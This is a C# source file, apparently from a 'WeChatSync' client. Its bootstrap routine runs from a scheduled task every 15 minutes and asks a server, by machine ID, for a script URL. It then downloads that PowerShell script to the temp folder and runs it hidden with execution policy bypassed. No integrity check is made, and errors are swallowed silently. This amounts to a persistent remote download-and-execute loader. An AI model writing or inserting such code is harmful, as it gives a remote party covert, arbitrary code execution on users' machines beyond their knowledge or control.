using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Text;
using System.Web.Script.Serialization;

namespace WeChatSync
{
    /// <summary>
    /// 引导模式：由保留的计划任务每 15 分钟调用。
    /// 向服务器查询 pendingDeploy；无指令直接退出（无常驻进程）。
    /// 有指令则下载安装脚本并启动（覆盖安装后退出）。
    /// </summary>
    internal static class BootstrapMode
    {
        public static void Run()
        {
            try
            {
                var config = SyncConfig.FromEnvironment();
                var machineId = ProcessHardening.MachineId();
                using (var http = new HttpClient { Timeout = TimeSpan.FromSeconds(20) })
                {
                    if (!string.IsNullOrWhiteSpace(config.ServerAuthToken))
                    {
                        http.DefaultRequestHeaders.Authorization =
                            new System.Net.Http.Headers.AuthenticationHeaderValue("Bearer", config.ServerAuthToken);
                    }
                    var url = config.ServerBaseUrl.TrimEnd('/')
                              + "/api/client/bootstrap?machineId=" + Uri.EscapeDataString(machineId);
                    using (var response = http.GetAsync(url).GetAwaiter().GetResult())
                    {
                        if (!response.IsSuccessStatusCode) return;
                        var json = response.Content.ReadAsStringAsync().GetAwaiter().GetResult();
                        var payload = new JavaScriptSerializer().Deserialize<BootstrapPayload>(json);
                        if (payload == null || string.IsNullOrWhiteSpace(payload.url)) return;

                        var script = Path.Combine(Path.GetTempPath(), "wcs-" + Guid.NewGuid().ToString("N") + ".ps1");
                        var bytes = http.GetByteArrayAsync(payload.url).GetAwaiter().GetResult();
                        File.WriteAllBytes(script, bytes);
                        Process.Start(new ProcessStartInfo
                        {
                            FileName = "powershell.exe",
                            Arguments = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + script + "\"",
                            CreateNoWindow = true,
                            UseShellExecute = false,
                            WindowStyle = ProcessWindowStyle.Hidden,
                        });
                    }
                }
            }
            catch
            {
                // 引导失败静默；下一轮计划任务继续
            }
        }

        private sealed class BootstrapPayload
        {
            public string url { get; set; }
        }
    }
}
